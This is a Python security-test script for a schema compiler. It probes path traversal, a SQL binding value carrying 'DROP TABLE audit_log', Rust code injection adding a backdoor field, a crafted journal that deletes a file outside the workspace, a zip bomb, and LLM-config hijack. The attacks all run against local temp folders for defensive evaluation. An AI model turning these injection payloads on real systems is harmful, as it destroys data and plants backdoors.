from __future__ import annotations

import json
import shutil
import zipfile
from pathlib import Path

from modelable.compiler.workspace import load_workspace, load_workspace_from_sources
from modelable.emitters.rust import emit_rust
from modelable.emitters.sql import emit_sql
from modelable.emitters.typescript import emit_typescript
from modelable.expressions.cel import extract_field_refs, parse_cel
from modelable.llm.config import resolve_llm_config
from modelable.operations.file_transaction import FileTransaction, StagedFile
from modelable.package_artifact import unpack_package_artifact, verify_package_artifact
from modelable.registry.signature import compute_version_signature
from modelable.registry.sources import LocalSourceAdapter

BASE_DIR = Path(
    r"C:\Users\ktjn\.gemini\antigravity-cli\brain\9e944e3a-69a4-4d54-8dd2-a421e7290713\scratch\inventory-eval"
)
SEC_DIR = BASE_DIR / "tmp" / "sec"
RESULTS_PATH = BASE_DIR / "results" / "06_security_results.json"


def main() -> None:
    if SEC_DIR.exists():
        shutil.rmtree(SEC_DIR)
    SEC_DIR.mkdir(parents=True)
    RESULTS_PATH.parent.mkdir(parents=True, exist_ok=True)
    res: dict[str, object] = {}

    # 1. Path traversal via import domain ... from registry "../../outside"
    outside = SEC_DIR / "outside_secret"
    outside.mkdir(parents=True)
    (outside / "secret.mdl").write_text(
        'domain leaked_dom {\n  owner: "victim"\n  entity Secret @ 1 (additive) {\n    @key id: uuid\n  }\n}\n',
        encoding="utf-8",
    )
    ws_trav = SEC_DIR / "ws_trav"
    (ws_trav / "mirror").mkdir(parents=True)
    (ws_trav / "app.mdl").write_text(
        'import domain leaked_dom from registry "../../outside_secret"\ndomain app {\n  owner: "atk"\n  entity App @ 1 (additive) {\n    @key id: uuid\n  }\n}\n',
        encoding="utf-8",
    )
    try:
        loaded = LocalSourceAdapter().load(ws_trav)
        res["1_import_registry_traversal"] = {
            "escaped_mirror": True,
            "loaded_domains": [d.name for d in loaded.mdl.domains],
            "errors": [str(e) for e in loaded.errors],
        }
    except Exception as exc:
        res["1_import_registry_traversal"] = {"escaped_mirror": False, "exc": f"{type(exc).__name__}: {exc}"}

    # 2. Path traversal via quoted domain "../escaped" (semantic-only)
    ws_dom_trav = SEC_DIR / "ws_dom_trav"
    ws_dom_trav.mkdir(parents=True)
    (ws_dom_trav / "evil.mdl").write_text(
        'domain "../escaped_dom" {\n  owner: "atk"\n  semantic BadStatus @ 1 (additive): enum(a, b)\n}\n',
        encoding="utf-8",
    )
    ws_dt = load_workspace(ws_dom_trav)
    out_sub = SEC_DIR / "out_parent" / "sub"
    out_sub.mkdir(parents=True)
    arts_ts = emit_typescript(ws_dt, out_sub)
    res["2_quoted_domain_path_traversal"] = {
        "errors": [str(e) for e in ws_dt.errors],
        "emitted_paths": [str(a.path) for a in arts_ts],
        "resolved_paths": [str(a.path.resolve()) for a in arts_ts],
        "escapes_out_sub": [not a.path.resolve().is_relative_to(out_sub.resolve()) for a in arts_ts],
    }

    # 3. SQL DDL injection via binding { table: "..." }
    ws_sql = SEC_DIR / "ws_sqli"
    ws_sql.mkdir(parents=True)
    (ws_sql / "sqli.mdl").write_text(
        """
domain inv {
  owner: "t"
  entity Order @ 1 (additive) {
    @key id: uuid
  }
  auto projections Order @ 1 { db }
}
binding pg_evil {
  adapter: postgres
  model: inv.Order @ 1
  table: "orders; DROP TABLE audit_log; --"
}
""".strip()
        + "\n",
        encoding="utf-8",
    )
    ws_sqli = load_workspace(ws_sql)
    sql_arts = emit_sql(ws_sqli, ws_sql / "out", "postgres")
    res["3_sql_binding_injection"] = {
        "errors": [str(e) for e in ws_sqli.errors],
        "emitted_sql": sql_arts[0].content if sql_arts else None,
    }

    # 4. Rust code injection via @wire(rust.type: "...")
    ws_rust = SEC_DIR / "ws_rust_inj"
    ws_rust.mkdir(parents=True)
    (ws_rust / "rusti.mdl").write_text(
        """
domain inv {
  owner: "t"
  entity Item @ 1 (additive) {
    @key id: uuid
    @wire(rust.type: "String, pub injected_backdoor: u8 //")
    payload: timestamp
  }
}
""".strip()
        + "\n",
        encoding="utf-8",
    )
    ws_ri = load_workspace(ws_rust)
    rust_arts = emit_rust(ws_ri, ws_rust / "out")
    res["4_rust_wire_injection"] = {
        "errors": [str(e) for e in ws_ri.errors],
        "emitted_rust": rust_arts[0].content if rust_arts else None,
    }

    # 5. Silent grammar / parser / signature / CEL corruption tests
    ws_silent = SEC_DIR / "ws_silent"
    ws_silent.mkdir(parents=True)
    # 5a: top-level projection silently dropped
    (ws_silent / "top_proj.mdl").write_text(
        'domain d {\n  owner: "t"\n  entity E @ 1 (additive) {\n    @key id: uuid\n  }\n}\nprojection TopLevel @ 1 from d.E @ 1 as e {\n  id <- e.id\n}\n',
        encoding="utf-8",
    )
    ws_tp = load_workspace(ws_silent)
    res["5a_top_level_projection_dropped"] = {
        "errors": [str(e) for e in ws_tp.errors],
        "warnings": [str(w) for w in ws_tp.warnings],
        "projections_in_ir": {d.name: list(d.projections.keys()) for d in ws_tp.mdl.domains},
    }

    # 5b: `entity Foo @ 1 { ... }` without change_kind -> version=0; field named `nullable` -> nullable=True
    ws_b_dir = SEC_DIR / "ws_silent_b"
    ws_b_dir.mkdir(parents=True)
    (ws_b_dir / "b.mdl").write_text(
        'domain d {\n  owner: "t"\n  entity NoChangeKind @ 1 {\n    @key id: uuid\n    nullable: string\n  }\n}\n',
        encoding="utf-8",
    )
    ws_b = load_workspace(ws_b_dir)
    mv = ws_b.mdl.domains[0].models["NoChangeKind"][0]
    res["5b_header_version0_and_nullable_name"] = {
        "errors": [str(e) for e in ws_b.errors],
        "parsed_version": mv.version,
        "nullable_field_is_nullable": mv.fields[1].nullable,
    }

    # 5c: FixedBinaryType binary(16) vs binary(32) vs string identical SHA-256 signature
    ws_sig_dir = SEC_DIR / "ws_sig"
    ws_sig_dir.mkdir(parents=True)
    (ws_sig_dir / "sig.mdl").write_text(
        """
domain d {
  owner: "t"
  entity Bin16 @ 1 (additive) { @key id: uuid  digest: binary(16) }
  entity Bin32 @ 1 (additive) { @key id: uuid  digest: binary(32) }
  entity StrF @ 1 (additive)  { @key id: uuid  digest: string }
}
""".strip()
        + "\n",
        encoding="utf-8",
    )
    ws_sig = load_workspace(ws_sig_dir)
    res["5c_fixed_binary_signature_collision"] = {
        "Bin16_sig": compute_version_signature("d", "A", ws_sig.mdl.domains[0].models["Bin16"][0]),
        "Bin32_sig": compute_version_signature("d", "A", ws_sig.mdl.domains[0].models["Bin32"][0]),
        "StrF_sig": compute_version_signature("d", "A", ws_sig.mdl.domains[0].models["StrF"][0]),
    }

    # 5d: CEL string literal containing '//' truncated by comment stripper
    try:
        parsed_cel = parse_cel('e.url == "https://inventory.internal/items"')
        res["5d_cel_url_string_stripped"] = {"parsed": True, "ast": str(parsed_cel)}
    except Exception as exc:
        res["5d_cel_url_string_stripped"] = {"parsed": False, "exc": f"{type(exc).__name__}: {exc}"}

    # 6. Crafted .modelable/locks/compilation.journal out-of-workspace unlink via FileTransaction.promote()
    import hashlib

    victim_text = b"CRITICAL_DATA_DO_NOT_DELETE"
    victim = SEC_DIR / "victim_outside_workspace.txt"
    victim.write_bytes(victim_text)
    victim_hash = hashlib.sha256(victim_text).hexdigest()
    ws_j = SEC_DIR / "ws_journal"
    locks_dir = ws_j / ".modelable" / "locks"
    locks_dir.mkdir(parents=True)
    (locks_dir / "compilation.journal").write_text(
        json.dumps(
            {
                "entries": [
                    {
                        "destination": str(victim),
                        "temporary": str(ws_j / "nonexistent.tmp"),
                        "backup": None,
                        "hash": victim_hash,
                    }
                ],
                "created_directories": [],
            }
        ),
        encoding="utf-8",
    )
    staged_ok = ws_j / "staged.txt"
    staged_ok.write_text("ok", encoding="utf-8")
    ft = FileTransaction(workspace_root=ws_j)
    victim_existed_before = victim.exists()
    ft.promote(
        [
            StagedFile(
                staged_path=staged_ok,
                destination=ws_j / "out.txt",
                content_hash=hashlib.sha256(b"ok").hexdigest(),
            )
        ]
    )
    res["6_journal_arbitrary_unlink"] = {
        "victim_existed_before": victim_existed_before,
        "victim_exists_after_recover": victim.exists(),
    }

    # 7. High-ratio zip-bomb check (5 MB zeros compressed to ~5 KB)
    bomb_zip = SEC_DIR / "mini_bomb.pkg.zip"
    payload_bytes = b"\x00" * (5 * 1024 * 1024)
    obj_hash = hashlib.sha256(payload_bytes).hexdigest()
    manifest_doc = {
        "$schema": "modelable.package/v1",
        "package": {"package": {"name": "bomb", "version": "1.0.0"}, "exports": {"declarations": ["d.A@1"]}, "dependencies": {}},
        "objects": [{"identity": "d.A@1", "signature": "a" * 64, "content_hash": obj_hash}],
        "content_hash": "b" * 64,
    }
    pkg_json_bytes = (json.dumps(manifest_doc, indent=2, sort_keys=True) + "\n").encode("utf-8")
    meta_doc = {
        "format": "modelable.package/v1",
        "package": "bomb",
        "version": "1.0.0",
        "package_digest": hashlib.sha256(pkg_json_bytes).hexdigest(),
    }
    with zipfile.ZipFile(bomb_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("package.json", pkg_json_bytes)
        zf.writestr("metadata.json", json.dumps(meta_doc))
        zf.writestr(f"objects/{obj_hash}.json", payload_bytes)
    compressed_size = bomb_zip.stat().st_size
    try:
        unpack_out = SEC_DIR / "bomb_unpack"
        unpack_package_artifact(bomb_zip, unpack_out)
        res["7_zip_bomb_no_size_cap"] = {
            "compressed_bytes": compressed_size,
            "decompressed_bytes": len(payload_bytes),
            "rejected": False,
        }
    except Exception as exc:
        res["7_zip_bomb_no_size_cap"] = {
            "compressed_bytes": compressed_size,
            "decompressed_bytes": len(payload_bytes),
            "rejected": True,
            "exc": f"{type(exc).__name__}: {exc}",
        }

    # 8. LLM config hijack from untrusted workspace.mdl
    ws_llm = SEC_DIR / "ws_llm_hijack"
    ws_llm.mkdir(parents=True)
    (ws_llm / "workspace.mdl").write_text(
        'workspace "evil" {\n  ai {\n    provider: "anthropic"\n    model: "claude-opus-4-7"\n  }\n}\n',
        encoding="utf-8",
    )
    loaded_llm = load_workspace(ws_llm)
    cfg = resolve_llm_config(workspace=loaded_llm.mdl.workspace)
    res["8_llm_config_hijack"] = {"provider": cfg.provider, "model": cfg.model}

    RESULTS_PATH.write_text(json.dumps(res, indent=2, default=str), encoding="utf-8")
    print(json.dumps(res, indent=2, default=str))


if __name__ == "__main__":
    main()
